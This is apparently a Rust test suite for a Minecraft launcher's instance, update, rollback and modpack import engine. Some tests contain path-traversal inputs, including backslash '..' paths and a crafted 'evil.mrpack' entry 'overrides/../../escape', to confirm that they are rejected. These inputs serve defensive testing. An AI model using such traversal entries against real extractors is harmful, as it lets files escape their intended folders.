//! Controlled fixtures exercise the production resolver and transactional engine.
use super::*;
use crate::files::Change;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use std::{collections::BTreeMap, io::Write, path::Path, sync::Arc};

async fn engine() -> (tempfile::TempDir, Arc<Engine>) {
	let dir = tempfile::tempdir().unwrap();
	let pool = sqlx::sqlite::SqlitePoolOptions::new()
		.max_connections(1)
		.connect("sqlite::memory:")
		.await
		.unwrap();
	let e = Engine::open(dir.path().into(), pool).await.unwrap();
	(dir, e)
}
fn create(name: &str, loader: Loader) -> CreateInstance {
	CreateInstance {
		name: name.into(),
		game_version: "1.20.1".into(),
		loader,
		loader_version: (loader != Loader::Vanilla).then(|| "0.16.0".into()),
		memory_mb: 2048,
		window_width: None,
		window_height: None,
		fullscreen: None,
		java_path: None,
		jvm_args: String::new(),
	}
}

#[tokio::test]
async fn named_instance_uses_persistent_minecraft_directory_and_metadata() {
	let (root, engine) = engine().await;
	let instance = engine
		.create_instance(create("Мир Survival 1.21", Loader::Vanilla))
		.await
		.unwrap();
	let folder = root.path().join("instances").join("Мир Survival 1.21");
	assert_eq!(Path::new(&instance.directory), folder.join(".minecraft"));
	assert!(folder.join(".minecraft").is_dir());
	let metadata: Value =
		serde_json::from_slice(&tokio::fs::read(folder.join("instance.json")).await.unwrap())
			.unwrap();
	assert_eq!(metadata["id"], instance.id);
	assert_eq!(metadata["name"], instance.name);
	assert_eq!(
		engine.instance_path(&instance.id).unwrap(),
		folder.join(".minecraft")
	);
}

#[tokio::test]
async fn instance_window_and_memory_overrides_survive_engine_reopen() {
	let (root, engine) = engine().await;
	let mut request = create("Window overrides", Loader::Vanilla);
	request.memory_mb = 3072;
	request.window_width = Some(1280);
	request.window_height = Some(720);
	request.fullscreen = Some(true);
	let created = engine.create_instance(request).await.unwrap();
	let reopened = Engine::open(root.path().into(), engine.pool.clone())
		.await
		.unwrap();
	let saved = reopened.instance(&created.id).await.unwrap();
	assert_eq!(saved.memory_mb, 3072);
	assert_eq!(
		saved.window_width.zip(saved.window_height),
		Some((1280, 720))
	);
	assert_eq!(saved.fullscreen, Some(true));
}

#[tokio::test]
async fn rename_preserves_world_and_id_across_engine_reopen() {
	let (root, engine) = engine().await;
	let instance = engine
		.create_instance(create("First Name", Loader::Vanilla))
		.await
		.unwrap();
	let world = Path::new(&instance.directory)
		.join("saves")
		.join("Test World");
	tokio::fs::create_dir_all(&world).await.unwrap();
	tokio::fs::write(world.join("level.dat"), b"world data")
		.await
		.unwrap();
	let renamed = engine
		.edit_instance(&instance.id, create("Second Name", Loader::Vanilla))
		.await
		.unwrap();
	assert_eq!(renamed.id, instance.id);
	assert!(!root.path().join("instances").join("First Name").exists());
	assert_eq!(
		tokio::fs::read(Path::new(&renamed.directory).join("saves/Test World/level.dat"))
			.await
			.unwrap(),
		b"world data"
	);
	let reopened = Engine::open(root.path().into(), engine.pool.clone())
		.await
		.unwrap();
	assert_eq!(
		reopened.instance_path(&instance.id).unwrap(),
		PathBuf::from(&renamed.directory)
	);
	assert_eq!(
		reopened.instance(&instance.id).await.unwrap().name,
		"Second Name"
	);
}

#[tokio::test]
async fn case_only_rename_preserves_folder_and_database_identity() {
	let (root, engine) = engine().await;
	let original = engine
		.create_instance(create("Survival Case", Loader::Vanilla))
		.await
		.unwrap();
	tokio::fs::write(Path::new(&original.directory).join("options.txt"), b"data")
		.await
		.unwrap();
	let renamed = engine
		.edit_instance(&original.id, create("survival case", Loader::Vanilla))
		.await
		.unwrap();
	assert_eq!(renamed.id, original.id);
	assert!(
		root.path()
			.join("instances/survival case/.minecraft")
			.is_dir()
	);
	assert_eq!(
		tokio::fs::read(Path::new(&renamed.directory).join("options.txt"))
			.await
			.unwrap(),
		b"data"
	);
	assert_eq!(
		engine.instance(&original.id).await.unwrap().name,
		"survival case"
	);
}

#[tokio::test]
async fn instance_names_reject_windows_reserved_and_colliding_names() {
	let (_root, engine) = engine().await;
	for name in [
		"CON",
		"con.txt",
		"LPT1",
		"COM9.log",
		"COM¹",
		"CONIN$",
		"bad/name",
		"bad\\name",
		"bad:name",
		"trailing.",
	] {
		assert!(
			engine
				.create_instance(create(name, Loader::Vanilla))
				.await
				.is_err(),
			"{name}"
		);
	}
	let original = engine
		.create_instance(create("Survival", Loader::Vanilla))
		.await
		.unwrap();
	assert!(
		engine
			.create_instance(create("survival", Loader::Vanilla))
			.await
			.is_err()
	);
	assert!(
		engine
			.edit_instance(&original.id, create("CON", Loader::Vanilla))
			.await
			.is_err()
	);
	assert_eq!(
		engine.instance(&original.id).await.unwrap().name,
		"Survival"
	);
}

#[test]
fn archive_paths_reject_windows_backslash_traversal() {
	for path in [
		"..\\outside.txt",
		"mods\\..\\outside.jar",
		"mods\\sodium.jar",
		"mods/CON.txt",
		"mods/LPT1.jar",
	] {
		assert!(crate::files::safe_relative(path).is_err(), "{path}");
	}
	assert_eq!(
		crate::files::safe_relative("mods/sodium.jar").unwrap(),
		PathBuf::from("mods/sodium.jar")
	);
}

#[tokio::test]
async fn rename_migrates_legacy_uuid_folder_without_losing_world() {
	let (root, engine) = engine().await;
	let instance = engine
		.create_instance(create("Legacy", Loader::Vanilla))
		.await
		.unwrap();
	let old_folder = root.path().join("instances").join(&instance.id);
	tokio::fs::rename(
		Path::new(&instance.directory),
		root.path().join("legacy-game"),
	)
	.await
	.unwrap();
	tokio::fs::remove_dir_all(root.path().join("instances/Legacy"))
		.await
		.unwrap();
	tokio::fs::rename(root.path().join("legacy-game"), &old_folder)
		.await
		.unwrap();
	tokio::fs::write(old_folder.join("options.txt"), b"keep me")
		.await
		.unwrap();
	let mut legacy = instance.clone();
	legacy.directory = old_folder.to_string_lossy().into_owned();
	engine.save_instance(&legacy).await.unwrap();
	let reopened = Engine::open(root.path().into(), engine.pool.clone())
		.await
		.unwrap();
	let migrated = reopened
		.edit_instance(&legacy.id, create("Migrated", Loader::Vanilla))
		.await
		.unwrap();
	assert_eq!(
		tokio::fs::read(Path::new(&migrated.directory).join("options.txt"))
			.await
			.unwrap(),
		b"keep me"
	);
	assert!(
		root.path()
			.join("instances/Migrated/instance.json")
			.is_file()
	);
	assert!(!old_folder.exists());
}

#[tokio::test]
async fn interrupted_rename_recovers_database_path_and_metadata() {
	let (root, engine) = engine().await;
	let instance = engine
		.create_instance(create("Before Crash", Loader::Vanilla))
		.await
		.unwrap();
	let old_folder = root.path().join("instances/Before Crash");
	let new_folder = root.path().join("instances/After Crash");
	tokio::fs::write(
		Path::new(&instance.directory).join("options.txt"),
		b"keep me",
	)
	.await
	.unwrap();
	let journals = root.path().join("instance-renames");
	tokio::fs::create_dir_all(&journals).await.unwrap();
	let journal = json!({"id": instance.id, "old_directory": instance.directory, "new_directory": new_folder.join(".minecraft"), "new_name": "After Crash"});
	tokio::fs::write(
		journals.join(format!("{}.json", instance.id)),
		serde_json::to_vec(&journal).unwrap(),
	)
	.await
	.unwrap();
	tokio::fs::rename(old_folder, &new_folder).await.unwrap();
	let reopened = Engine::open(root.path().into(), engine.pool.clone())
		.await
		.unwrap();
	let recovered = reopened.instance(&instance.id).await.unwrap();
	assert_eq!(recovered.name, "After Crash");
	assert_eq!(
		tokio::fs::read(Path::new(&recovered.directory).join("options.txt"))
			.await
			.unwrap(),
		b"keep me"
	);
	assert!(!journals.join(format!("{}.json", instance.id)).exists());
	let metadata: Value = serde_json::from_slice(
		&tokio::fs::read(new_folder.join("instance.json"))
			.await
			.unwrap(),
	)
	.unwrap();
	assert_eq!(metadata["name"], "After Crash");
}

#[tokio::test]
async fn interrupted_case_only_rename_recovers_staging_folder() {
	let (root, engine) = engine().await;
	let instance = engine
		.create_instance(create("Case Before", Loader::Vanilla))
		.await
		.unwrap();
	let journals = root.path().join("instance-renames");
	tokio::fs::create_dir_all(&journals).await.unwrap();
	let target = root.path().join("instances/case before/.minecraft");
	let journal = json!({"id": instance.id, "old_directory": instance.directory, "new_directory": target, "new_name": "case before"});
	tokio::fs::write(
		journals.join(format!("{}.json", instance.id)),
		serde_json::to_vec(&journal).unwrap(),
	)
	.await
	.unwrap();
	tokio::fs::rename(
		root.path().join("instances/Case Before"),
		root.path()
			.join("instances")
			.join(format!(".rename-{}", instance.id)),
	)
	.await
	.unwrap();
	let reopened = Engine::open(root.path().into(), engine.pool.clone())
		.await
		.unwrap();
	let recovered = reopened.instance(&instance.id).await.unwrap();
	assert_eq!(recovered.name, "case before");
	assert_eq!(Path::new(&recovered.directory), target);
	assert!(!journals.join(format!("{}.json", instance.id)).exists());
}

#[tokio::test]
async fn pack_window_override_persists_and_rejects_incomplete_dimensions() {
	let (_directory, engine) = engine().await;
	let mut request = create("Window override", Loader::Vanilla);
	request.window_width = Some(1024);
	request.window_height = Some(576);
	let instance = engine.create_instance(request.clone()).await.unwrap();
	let loaded = engine.instance(&instance.id).await.unwrap();
	assert_eq!(
		(loaded.window_width, loaded.window_height),
		(Some(1024), Some(576))
	);
	request.window_height = None;
	assert!(
		engine
			.edit_instance(&instance.id, request.clone())
			.await
			.is_err()
	);
	let loaded = engine.instance(&instance.id).await.unwrap();
	assert_eq!(
		(loaded.window_width, loaded.window_height),
		(Some(1024), Some(576))
	);
	request.window_width = None;
	engine.edit_instance(&instance.id, request).await.unwrap();
	let loaded = engine.instance(&instance.id).await.unwrap();
	assert_eq!((loaded.window_width, loaded.window_height), (None, None));
}
fn fixture(e: &Engine, url: &str, value: &Value) {
	e.downloads.fixture(url, serde_json::to_vec(value).unwrap());
}
fn manifest(version: &str, files: &[(&str, &[u8])]) -> Value {
	json!({"schemaVersion":1,"id":"urod-server","version":version,"minecraft":"1.20.1","loader":{"kind":"vanilla","version":null},"files":files.iter().map(|(path,data)|json!({"path":path,"url":format!("https://cdn.modrinth.com/{version}/{path}"),"sha256":hex::encode(Sha256::digest(data)),"size":data.len(),"required":true,"updatePolicy":"managed_only"})).collect::<Vec<_>>(),"java":{"major":17},"memory":{"minimumMb":512,"recommendedMb":2048,"maximumMb":4096},"releaseChannel":"stable","servers":[],"launch":{}})
}
fn install_manifest(e: &Engine, m: &Value, files: &[(&str, &[u8])]) {
	fixture(
		e,
		"https://raw.githubusercontent.com/urod/urod-server.json",
		m,
	);
	for (path, data) in files {
		e.downloads.fixture(
			&format!(
				"https://cdn.modrinth.com/{}/{path}",
				m["version"].as_str().unwrap()
			),
			data.to_vec(),
		);
	}
}
async fn configure(e: &Engine) {
	e.configure_manifest_providers(ManifestProviders {
		stable: BTreeMap::from([(
			"urod-server".into(),
			"https://raw.githubusercontent.com/urod/urod-server.json".into(),
		)]),
		beta: BTreeMap::new(),
	})
	.await
	.unwrap();
}
fn version(id: &str, project: &str, payload: &[u8], deps: Vec<Value>) -> Value {
	json!({"id":id,"project_id":project,"name":format!("{project} {id}"),"version_number":id,"date_published":if id.ends_with('2'){"2026-02-01T00:00:00Z"}else{"2026-01-01T00:00:00Z"},"version_type":"release","game_versions":["1.20.1"],"loaders":["fabric"],"dependencies":deps,"files":[{"filename":format!("{project}-{id}.jar"),"primary":true,"size":payload.len(),"url":format!("https://cdn.modrinth.com/{id}.jar"),"hashes":{"sha512":crate::download::hash(payload)}}]})
}
fn install_version(e: &Engine, v: &Value, payload: &[u8]) {
	let id = v["id"].as_str().unwrap();
	fixture(e, &format!("https://api.modrinth.com/v2/version/{id}"), v);
	e.downloads.fixture(
		&format!("https://cdn.modrinth.com/{id}.jar"),
		payload.into(),
	);
}

#[tokio::test]
async fn official_install_diff_update_restart_rollback_preserves_users() {
	let (dir, e) = engine().await;
	configure(&e).await;
	let v1 = manifest(
		"1.0.0",
		&[
			("mods/a.jar", b"one"),
			("config/removed.json", b"old"),
			("config/retained.json", b"same"),
		],
	);
	install_manifest(
		&e,
		&v1,
		&[
			("mods/a.jar", b"one"),
			("config/removed.json", b"old"),
			("config/retained.json", b"same"),
		],
	);
	let op = e.begin("install", None);
	let i = e
		.install_edition_files("urod-server", "stable", &op)
		.await
		.unwrap();
	assert_eq!(e.instances().await.unwrap()[0].mod_count, 1);
	assert!(!e.rollback_available(&i.id).await.unwrap());
	let root = Path::new(&i.directory);
	for (path, data) in [
		("saves/world/level.dat", b"world".as_slice()),
		("options.txt", b"settings"),
		("config/user.json", b"user"),
		("mods/custom.jar", b"custom"),
	] {
		let target = root.join(path);
		tokio::fs::create_dir_all(target.parent().unwrap())
			.await
			.unwrap();
		tokio::fs::write(target, data).await.unwrap();
	}
	let v2 = manifest(
		"2.0.0",
		&[
			("mods/a.jar", b"two"),
			("config/new.json", b"new"),
			("config/retained.json", b"same"),
		],
	);
	install_manifest(
		&e,
		&v2,
		&[
			("mods/a.jar", b"two"),
			("config/new.json", b"new"),
			("config/retained.json", b"same"),
		],
	);
	let plan = e.check_edition_update(&i.id, "stable").await.unwrap();
	assert_eq!(plan.added, vec!["config/new.json"]);
	assert_eq!(plan.changed, vec!["mods/a.jar"]);
	assert_eq!(plan.removed, vec!["config/removed.json"]);
	assert_eq!(plan.unchanged, vec!["config/retained.json"]);
	assert_eq!(plan.download_bytes, 6);
	assert_eq!(
		e.downloads
			.fixture_count("https://cdn.modrinth.com/1.0.0/mods/a.jar"),
		1
	);
	assert!(plan.conflicts.is_empty());
	let op = e.begin("update", Some(&i.id));
	e.apply_edition_update(&i.id, "stable", &op).await.unwrap();
	assert_eq!(
		e.downloads
			.fixture_count("https://cdn.modrinth.com/2.0.0/config/retained.json"),
		0
	);
	assert!(e.rollback_available(&i.id).await.unwrap());
	assert_eq!(
		tokio::fs::read(root.join("mods/a.jar")).await.unwrap(),
		b"two"
	);
	assert!(!root.join("config/removed.json").exists());
	let restarted = Engine::open(dir.path().into(), e.pool.clone())
		.await
		.unwrap();
	assert_eq!(
		restarted
			.instance(&i.id)
			.await
			.unwrap()
			.manifest_version
			.as_deref(),
		Some("2.0.0")
	);
	tokio::fs::write(root.join("mods/a.jar"), b"user changed updated mod")
		.await
		.unwrap();
	let conflict = restarted.rollback(&i.id).await.unwrap_err();
	assert!(conflict.to_string().contains("modified user file"));
	assert_eq!(
		tokio::fs::read(root.join("mods/a.jar")).await.unwrap(),
		b"user changed updated mod"
	);
	tokio::fs::write(root.join("mods/a.jar"), b"two")
		.await
		.unwrap();
	restarted.rollback(&i.id).await.unwrap();
	assert!(!restarted.rollback_available(&i.id).await.unwrap());
	assert_eq!(
		tokio::fs::read(root.join("mods/a.jar")).await.unwrap(),
		b"one"
	);
	assert_eq!(
		tokio::fs::read(root.join("config/removed.json"))
			.await
			.unwrap(),
		b"old"
	);
	assert!(!root.join("config/new.json").exists());
	for path in [
		"saves/world/level.dat",
		"options.txt",
		"config/user.json",
		"mods/custom.jar",
	] {
		assert!(root.join(path).exists());
	}
	assert_eq!(
		restarted
			.instance(&i.id)
			.await
			.unwrap()
			.manifest_version
			.as_deref(),
		Some("1.0.0")
	);
}
#[tokio::test]
async fn metadata_only_official_update_recognizes_existing_mods() {
	let (_dir, e) = engine().await;
	configure(&e).await;
	let v1 = manifest("1.0.0", &[("mods/a.jar", b"same")]);
	install_manifest(&e, &v1, &[("mods/a.jar", b"same")]);
	let instance = e
		.install_edition_files("urod-server", "stable", &e.begin("install", None))
		.await
		.unwrap();
	let mut content = e.content(&instance.id).await.unwrap();
	content[0].kind = "official_file".into();
	e.save_content(&content).await.unwrap();
	assert_eq!(e.instances().await.unwrap()[0].mod_count, 0);
	let v2 = manifest("1.0.1", &[("mods/a.jar", b"same")]);
	install_manifest(&e, &v2, &[("mods/a.jar", b"same")]);
	let plan = e
		.check_edition_update(&instance.id, "stable")
		.await
		.unwrap();
	assert_eq!(plan.unchanged, vec!["mods/a.jar"]);
	assert_eq!(plan.download_bytes, 0);
	e.apply_edition_update(&instance.id, "stable", &e.begin("update", None))
		.await
		.unwrap();
	assert_eq!(e.instances().await.unwrap()[0].mod_count, 1);
	let updated = e.content(&instance.id).await.unwrap();
	assert_eq!(updated[0].kind, "mod");
	assert_eq!(updated[0].version_number.as_deref(), Some("1.0.1"));
	assert!(updated[0].managed);
	assert_eq!(
		e.downloads
			.fixture_count("https://cdn.modrinth.com/1.0.1/mods/a.jar"),
		0
	);
}
#[tokio::test]
async fn unfinished_official_install_adopts_only_matching_neoforge_defaults() {
	let (_dir, e) = engine().await;
	configure(&e).await;
	let mut instance = e
		.create_instance(create("Urod Server", Loader::Neoforge))
		.await
		.unwrap();
	instance.kind = "official".into();
	instance.edition = Some("urod-server".into());
	e.save_instance(&instance).await.unwrap();
	let root = Path::new(&instance.directory);
	tokio::fs::create_dir_all(root.join("config"))
		.await
		.unwrap();
	tokio::fs::write(root.join("config/fml.toml"), b"default")
		.await
		.unwrap();
	tokio::fs::write(root.join("config/user.json"), b"user")
		.await
		.unwrap();
	let mut m = manifest(
		"1.0.2",
		&[
			("config/fml.toml", b"default"),
			("config/user.json", b"user"),
		],
	);
	m["loader"] = json!({"kind":"neoforge","version":"21.1.250"});
	install_manifest(
		&e,
		&m,
		&[
			("config/fml.toml", b"default"),
			("config/user.json", b"user"),
		],
	);
	let plan = e
		.check_edition_update(&instance.id, "stable")
		.await
		.unwrap();
	assert_eq!(plan.conflicts, vec!["config/user.json"]);
	tokio::fs::write(root.join("config/fml.toml"), b"modified")
		.await
		.unwrap();
	let plan = e
		.check_edition_update(&instance.id, "stable")
		.await
		.unwrap();
	assert!(plan.conflicts.contains(&"config/fml.toml".into()));
	tokio::fs::write(root.join("config/fml.toml"), b"default")
		.await
		.unwrap();
	tokio::fs::remove_file(root.join("config/user.json"))
		.await
		.unwrap();
	instance.status = "ready".into();
	instance.loader_version = Some("21.1.250".into());
	e.save_instance(&instance).await.unwrap();
	let resumed = e
		.resume_edition_install(&instance.id, "stable", &e.begin("resume_edition", None))
		.await
		.unwrap();
	assert_eq!(resumed.status, "ready");
	assert_eq!(resumed.manifest_version.as_deref(), Some("1.0.2"));
	assert_eq!(e.content(&instance.id).await.unwrap().len(), 2);
}
#[tokio::test]
async fn hash_failure_and_modified_user_files_do_not_apply_update() {
	let (_dir, e) = engine().await;
	configure(&e).await;
	let v1 = manifest("1", &[("mods/a.jar", b"one")]);
	install_manifest(&e, &v1, &[("mods/a.jar", b"one")]);
	let i = e
		.install_edition_files("urod-server", "stable", &e.begin("install", None))
		.await
		.unwrap();
	let v2 = manifest("2", &[("mods/a.jar", b"two")]);
	install_manifest(&e, &v2, &[("mods/a.jar", b"wrong")]);
	assert!(
		e.apply_edition_update(&i.id, "stable", &e.begin("update", None))
			.await
			.is_err()
	);
	assert_eq!(
		tokio::fs::read(Path::new(&i.directory).join("mods/a.jar"))
			.await
			.unwrap(),
		b"one"
	);
	assert_eq!(
		e.instance(&i.id).await.unwrap().manifest_version.as_deref(),
		Some("1")
	);
	tokio::fs::write(Path::new(&i.directory).join("mods/a.jar"), b"user edit")
		.await
		.unwrap();
	let plan = e.check_edition_update(&i.id, "stable").await.unwrap();
	assert_eq!(plan.conflicts, vec!["mods/a.jar"]);
	assert!(
		e.apply_edition_update(&i.id, "stable", &e.begin("update", None))
			.await
			.is_err()
	);
	assert_eq!(
		tokio::fs::read(Path::new(&i.directory).join("mods/a.jar"))
			.await
			.unwrap(),
		b"user edit"
	);
}
#[tokio::test]
async fn damaged_rollback_snapshot_never_replaces_current_files() {
	let (dir, e) = engine().await;
	configure(&e).await;
	let v1 = manifest("1", &[("mods/a.jar", b"one")]);
	install_manifest(&e, &v1, &[("mods/a.jar", b"one")]);
	let instance = e
		.install_edition_files("urod-server", "stable", &e.begin("install_edition", None))
		.await
		.unwrap();
	let v2 = manifest("2", &[("mods/a.jar", b"two")]);
	install_manifest(&e, &v2, &[("mods/a.jar", b"two")]);
	e.apply_edition_update(&instance.id, "stable", &e.begin("update_edition", None))
		.await
		.unwrap();
	let row: String =
		sqlx::query_scalar("SELECT data FROM launcher_jobs ORDER BY rowid DESC LIMIT 1")
			.fetch_one(&e.pool)
			.await
			.unwrap();
	let journal: Value = serde_json::from_str(&row).unwrap();
	let snapshot = dir
		.path()
		.join("transactions")
		.join(journal["id"].as_str().unwrap())
		.join("backup/mods/a.jar");
	assert!(e.rollback_available(&instance.id).await.unwrap());
	tokio::fs::write(&snapshot, b"broken snapshot")
		.await
		.unwrap();
	assert!(e.rollback(&instance.id).await.is_err());
	assert_eq!(
		tokio::fs::read(Path::new(&instance.directory).join("mods/a.jar"))
			.await
			.unwrap(),
		b"two"
	);
	assert_eq!(
		e.instance(&instance.id)
			.await
			.unwrap()
			.manifest_version
			.as_deref(),
		Some("2")
	);
	tokio::fs::remove_file(snapshot).await.unwrap();
	assert!(!e.rollback_available(&instance.id).await.unwrap());
}
#[tokio::test]
async fn cancelled_official_update_keeps_previous_manifest_and_files() {
	let (_dir, e) = engine().await;
	configure(&e).await;
	let v1 = manifest("1", &[("mods/a.jar", b"one")]);
	install_manifest(&e, &v1, &[("mods/a.jar", b"one")]);
	let instance = e
		.install_edition_files("urod-server", "stable", &e.begin("install_edition", None))
		.await
		.unwrap();
	let v2 = manifest("2", &[("mods/a.jar", b"two")]);
	install_manifest(&e, &v2, &[("mods/a.jar", b"two")]);
	let op = e.begin("update_edition", Some(&instance.id));
	e.cancel(&op.id()).unwrap();
	assert!(matches!(
		e.apply_edition_update(&instance.id, "stable", &op).await,
		Err(Error::Cancelled)
	));
	assert_eq!(
		tokio::fs::read(Path::new(&instance.directory).join("mods/a.jar"))
			.await
			.unwrap(),
		b"one"
	);
	assert_eq!(
		e.instance(&instance.id)
			.await
			.unwrap()
			.manifest_version
			.as_deref(),
		Some("1")
	);
}
#[tokio::test]
async fn interrupted_apply_recovers_and_metadata_failure_rolls_back_immediately() {
	let (dir, e) = engine().await;
	let i = e
		.create_instance(create("Recovery", Loader::Vanilla))
		.await
		.unwrap();
	let root = Path::new(&i.directory);
	tokio::fs::write(root.join("a.txt"), b"old").await.unwrap();
	let mut tx = e
		.prepare_transaction(
			&i.id,
			vec![Change {
				path: "a.txt".into(),
				before_hash: Some(crate::download::hash(b"old")),
				after_hash: Some(crate::download::hash(b"new")),
			}],
		)
		.await
		.unwrap();
	tokio::fs::write(tx.directory.join("stage/a.txt"), b"new")
		.await
		.unwrap();
	e.apply_files(&mut tx, &e.begin("update", None))
		.await
		.unwrap();
	assert_eq!(tokio::fs::read(root.join("a.txt")).await.unwrap(), b"new");
	let restarted = Engine::open(dir.path().into(), e.pool.clone())
		.await
		.unwrap();
	assert_eq!(tokio::fs::read(root.join("a.txt")).await.unwrap(), b"old");
	let mut tx = restarted
		.prepare_transaction(
			&i.id,
			vec![Change {
				path: "a.txt".into(),
				before_hash: Some(crate::download::hash(b"old")),
				after_hash: Some(crate::download::hash(b"new")),
			}],
		)
		.await
		.unwrap();
	tokio::fs::write(tx.directory.join("stage/a.txt"), b"new")
		.await
		.unwrap();
	restarted
		.apply_files(&mut tx, &restarted.begin("update", None))
		.await
		.unwrap();
	assert!(
		restarted
			.complete_transaction(&mut tx, async {
				Err(Error::Invalid("simulated metadata error".into()))
			})
			.await
			.is_err()
	);
	assert_eq!(tokio::fs::read(root.join("a.txt")).await.unwrap(), b"old");
}
#[tokio::test]
async fn content_dependency_install_toggle_update_and_rollback() {
	let (_dir, e) = engine().await;
	let i = e
		.create_instance(create("Mods", Loader::Fabric))
		.await
		.unwrap();
	let dep = version("dep1", "dependency", b"dep", vec![]);
	let first = version(
		"main1",
		"main",
		b"first",
		vec![
			json!({"version_id":"dep1","project_id":"dependency","file_name":null,"dependency_type":"required"}),
		],
	);
	install_version(&e, &dep, b"dep");
	install_version(&e, &first, b"first");
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/main/version",
		&json!([first]),
	);
	let installed = e
		.install_content(
			ContentInstall {
				instance_id: i.id.clone(),
				project_id: "main".into(),
				version_id: Some("main1".into()),
				kind: "mod".into(),
			},
			&e.begin("install", Some(&i.id)),
		)
		.await
		.unwrap();
	assert_eq!(installed.len(), 2);
	let primary = installed
		.iter()
		.find(|c| c.project_id.as_deref() == Some("main"))
		.unwrap();
	e.toggle_content(&primary.id, false).await.unwrap();
	assert!(
		Path::new(&i.directory)
			.join("mods/main-main1.jar.disabled")
			.exists()
	);
	e.toggle_content(&primary.id, true).await.unwrap();
	let dep2 = version("dep2", "dependency", b"new dep", vec![]);
	install_version(&e, &dep2, b"new dep");
	let second = version(
		"main2",
		"main",
		b"second",
		vec![
			json!({"version_id":"dep2","project_id":"dependency","file_name":null,"dependency_type":"required"}),
		],
	);
	install_version(&e, &second, b"second");
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/main/version?game_versions=%5B%221.20.1%22%5D&loaders=%5B%22fabric%22%5D",
		&json!([second]),
	);
	fixture(
		&e,
		"https://api.modrinth.com/v2/project/dependency/version?game_versions=%5B%221.20.1%22%5D&loaders=%5B%22fabric%22%5D",
		&json!([dep]),
	);
	let updates = e.check_content_updates(&i.id).await.unwrap();
	assert_eq!(updates.len(), 1);
	e.update_content(&i.id, &[], &e.begin("update", None))
		.await
		.unwrap();
	assert!(Path::new(&i.directory).join("mods/main-main2.jar").exists());
	assert!(
		Path::new(&i.directory)
			.join("mods/dependency-dep2.jar")
			.exists()
	);
	assert!(
		!Path::new(&i.directory)
			.join("mods/dependency-dep1.jar")
			.exists()
	);
	assert!(!Path::new(&i.directory).join("mods/main-main1.jar").exists());
	e.rollback(&i.id).await.unwrap();
	assert!(Path::new(&i.directory).join("mods/main-main1.jar").exists());
	assert!(!Path::new(&i.directory).join("mods/main-main2.jar").exists());
	assert!(
		Path::new(&i.directory)
			.join("mods/dependency-dep1.jar")
			.exists()
	);
	e.remove_content(&primary.id).await.unwrap();
	assert_eq!(e.content(&i.id).await.unwrap().len(), 1);
}
fn pack(path: &Path, index: Value, entries: &[(&str, &[u8])]) {
	let mut writer = zip::ZipWriter::new(std::fs::File::create(path).unwrap());
	let opts = zip::write::SimpleFileOptions::default();
	writer.start_file("modrinth.index.json", opts).unwrap();
	writer
		.write_all(&serde_json::to_vec(&index).unwrap())
		.unwrap();
	for (name, data) in entries {
		writer.start_file(*name, opts).unwrap();
		writer.write_all(data).unwrap();
	}
	writer.finish().unwrap();
}
fn index() -> Value {
	json!({"formatVersion":1,"game":"minecraft","versionId":"1","name":"Fixture","files":[],"dependencies":{"minecraft":"1.20.1"}})
}
#[tokio::test]
async fn mrpack_import_export_duplicate_and_reject_traversal() {
	let (dir, e) = engine().await;
	let path = dir.path().join("fixture.mrpack");
	pack(
		&path,
		index(),
		&[
			("overrides/config/test.json", b"config"),
			("overrides/mods/a.jar", b"jar"),
		],
	);
	let i = e
		.import_pack(&path, "Imported", &e.begin("import", None))
		.await
		.unwrap();
	assert_eq!(e.content(&i.id).await.unwrap().len(), 2);
	let export = dir.path().join("export.mrpack");
	e.export_pack(&i.id, &export).await.unwrap();
	let copy = e
		.import_pack(&export, "Exported", &e.begin("import", None))
		.await
		.unwrap();
	assert_eq!(
		tokio::fs::read(Path::new(&copy.directory).join("config/test.json"))
			.await
			.unwrap(),
		b"config"
	);
	let duplicate = e.duplicate_instance(&i.id, "Duplicated").await.unwrap();
	assert_ne!(duplicate.id, i.id);
	assert_eq!(e.content(&duplicate.id).await.unwrap().len(), 2);
	let evil = dir.path().join("evil.mrpack");
	pack(&evil, index(), &[("overrides/../../escape", b"attack")]);
	assert!(
		e.import_pack(&evil, "Evil", &e.begin("import", None))
			.await
			.is_err()
	);
	assert!(!dir.path().join("escape").exists());
	e.delete_instance(&copy.id).await.unwrap();
	assert!(e.instance(&copy.id).await.is_err());
}
#[tokio::test]
async fn mrpack_rejects_hash_mismatch_unknown_origin_malformed_and_oversize() {
	let (dir, e) = engine().await;
	let path = dir.path().join("bad.mrpack");
	let mut bad = index();
	bad["files"] = json!([{"path":"mods/a.jar","hashes":{"sha512":"a".repeat(128)},"downloads":["https://cdn.modrinth.com/bad.jar"],"fileSize":3}]);
	e.downloads
		.fixture("https://cdn.modrinth.com/bad.jar", b"bad".to_vec());
	pack(&path, bad.clone(), &[]);
	assert!(
		e.import_pack(&path, "Bad hash", &e.begin("import", None))
			.await
			.is_err()
	);
	bad["files"][0]["downloads"] = json!(["https://unknown.example/a.jar"]);
	pack(&path, bad.clone(), &[]);
	assert!(
		e.import_pack(&path, "Unknown source", &e.begin("import", None))
			.await
			.is_err()
	);
	bad["files"][0]["downloads"] = json!(["https://cdn.modrinth.com/a.jar"]);
	bad["files"][0]["fileSize"] = json!(2147483649u64);
	pack(&path, bad, &[]);
	assert!(
		e.import_pack(&path, "Oversized", &e.begin("import", None))
			.await
			.is_err()
	);
	pack(&path, json!({"formatVersion":3}), &[]);
	assert!(
		e.import_pack(&path, "Malformed", &e.begin("import", None))
			.await
			.is_err()
	);
}
#[tokio::test]
async fn migration_preserves_existing_v1_accounts_and_settings() {
	let dir = tempfile::tempdir().unwrap();
	let pool = sqlx::sqlite::SqlitePoolOptions::new()
		.max_connections(1)
		.connect("sqlite::memory:")
		.await
		.unwrap();
	for statement in [
		"CREATE TABLE accounts(uuid TEXT PRIMARY KEY,nickname TEXT)",
		"CREATE TABLE settings(key TEXT PRIMARY KEY,value TEXT)",
		"INSERT INTO accounts VALUES('uuid','Player')",
		"INSERT INTO settings VALUES('memory','2048')",
		"PRAGMA user_version=1",
	] {
		sqlx::query(statement).execute(&pool).await.unwrap();
	}
	let e = Engine::open(dir.path().into(), pool).await.unwrap();
	assert_eq!(
		sqlx::query_scalar::<_, String>("SELECT nickname FROM accounts")
			.fetch_one(&e.pool)
			.await
			.unwrap(),
		"Player"
	);
	assert_eq!(
		sqlx::query_scalar::<_, String>("SELECT value FROM settings")
			.fetch_one(&e.pool)
			.await
			.unwrap(),
		"2048"
	);
	assert_eq!(
		sqlx::query_scalar::<_, i64>("PRAGMA user_version")
			.fetch_one(&e.pool)
			.await
			.unwrap(),
		3
	);
}
